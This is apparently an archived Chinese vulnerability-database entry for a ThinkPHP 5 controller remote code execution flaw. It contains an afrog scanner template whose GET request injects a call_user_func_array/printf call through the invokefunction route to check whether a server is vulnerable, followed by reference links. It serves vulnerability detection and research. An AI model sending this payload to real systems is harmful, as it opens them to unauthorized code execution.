---
title: 'thinkphp5-controller-rce: thinkphp5-controller-rce'
cve: ''
severity: 高危
type: ''
vendor: ''
product: thinkphp5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp5-controller-rce.yaml
biupoc_url: https://poc.biu.life/ti/Zk1fMS8eYXxnyFQdiSOyUMVfGSEMr1zguLq0HN00ByBYxc7HHimYyGWoHO_t5gAET4zN-Gw
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://y4er.com/posts/thinkphp5-rce/
- https://www.exploit-db.com/exploits/46150
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://blog.csdn.net/Nai_zui_jiang/article/details/142032893
- https://www.sonicwall.com/blog/thinkphp-remote-code-execution-rce-bug-is-actively-being-exploited
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.tenable.com/plugins/nessus/155964
---

# thinkphp5-controller-rce: thinkphp5-controller-rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Zk1fMS8eYXxnyFQdiSOyUMVfGSEMr1zguLq0HN00ByBYxc7HHimYyGWoHO_t5gAET4zN-Gw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：thinkphp5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

thinkphp5-controller-rce

## PoC

```yaml
id: thinkphp5-controller-rce

info:
  name: thinkphp5-controller-rce
  author: daffainfo
  severity: critical
  description: thinkphp5-controller-rce
  reference:
    - https://github.com/vulhub/vulhub/tree/master/thinkphp/5-rce

rules:
    r0:
        request:
            method: GET
            path: /index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=printf&vars[1][]=a29hbHIgaXMg%25%25d2F0Y2hpbmcgeW91
        expression: response.body.bcontains(b"a29hbHIgaXMg%d2F0Y2hpbmcgeW9129")
expression: r0()
```

独立文件：[`pocs/2025/2025_thinkphp5-controller-rce-thinkphp5-controller-rce.yaml`](../../pocs/2025/2025_thinkphp5-controller-rce-thinkphp5-controller-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp5-controller-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://y4er.com/posts/thinkphp5-rce/
- https://www.exploit-db.com/exploits/46150
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://blog.csdn.net/Nai_zui_jiang/article/details/142032893
- https://www.sonicwall.com/blog/thinkphp-remote-code-execution-rce-bug-is-actively-being-exploited
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.tenable.com/plugins/nessus/155964
